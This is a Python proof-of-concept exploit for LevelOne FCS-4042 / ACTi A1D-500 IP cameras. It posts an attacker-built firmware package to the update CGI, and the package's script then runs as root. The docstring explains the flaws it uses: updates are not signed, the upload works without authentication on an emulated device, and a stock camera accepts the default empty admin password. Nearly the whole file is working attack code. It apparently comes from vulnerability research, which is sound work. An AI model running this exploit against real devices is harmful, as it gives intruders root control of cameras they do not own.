#!/usr/bin/env python3
"""PoC for B13-20 (LevelOne FCS-4042 / ACTi A1D-500): upload an attacker-built update package to the camera's
firmware-save CGI exactly the way the vendor form does
(WebUI/setup/setup_maintain_firmware-file_frame.html:
   <form name="FIRMWARE_FORM" method="POST" enctype="multipart/form-data">
   <input type="FILE" name="URL_FIRMWARE_IMAGE"> ... action='/cgi-bin/cmd/update?FIRMWARE_SAVE').

No signature or hash exists in the update chain (/etc/init.d/firmware), so the package is flashed and its
fw_upg_patch/fw_upg_patch.sh is executed as root. The request needs no credentials: on the emulated device
(vendor A1D-500-V6.17.02-AC rootfs) the CGI ran the updater for an unauthenticated POST; on a stock camera the
upload page is guarded only by the default login admin/<empty> (etc/default/default.conf:4).

AUTHORIZED LAB USE ONLY - never point this at equipment you do not own. The device reboots after the update.

usage: http_upload.py <host> <port> <package.tgz> [user password]
       build the package first:  python3 build_evil_pkg.py evil.tgz
"""
import http.client, secrets, sys

host, port, pkg = sys.argv[1], int(sys.argv[2]), open(sys.argv[3], 'rb').read()
headers = {}
if len(sys.argv) > 4:
    import base64
    headers['Authorization'] = 'Basic ' + base64.b64encode(f'{sys.argv[4]}:{sys.argv[5]}'.encode()).decode()
bd = '----PoCBoundary' + secrets.token_hex(6)
body = (f'--{bd}\r\nContent-Disposition: form-data; name="URL_FIRMWARE_IMAGE"; filename="firmware.tgz"\r\n'
        f'Content-Type: application/octet-stream\r\n\r\n').encode() + pkg + f'\r\n--{bd}--\r\n'.encode()
headers.update({'Content-Type': f'multipart/form-data; boundary={bd}', 'Content-Length': str(len(body))})
c = http.client.HTTPConnection(host, port, timeout=60)
c.request('POST', '/cgi-bin/cmd/update?FIRMWARE_SAVE', body=body, headers=headers)
r = c.getresponse()
print('HTTP', r.status, r.reason, '|', r.read().decode(errors='replace').strip())
print("OK  = updater accepted the package (image written to flash, package script ran as root), device reboots")
print("ERROR: firmware image = updater refused it (/var/run/Fail, status in /var/run/fw_status)")
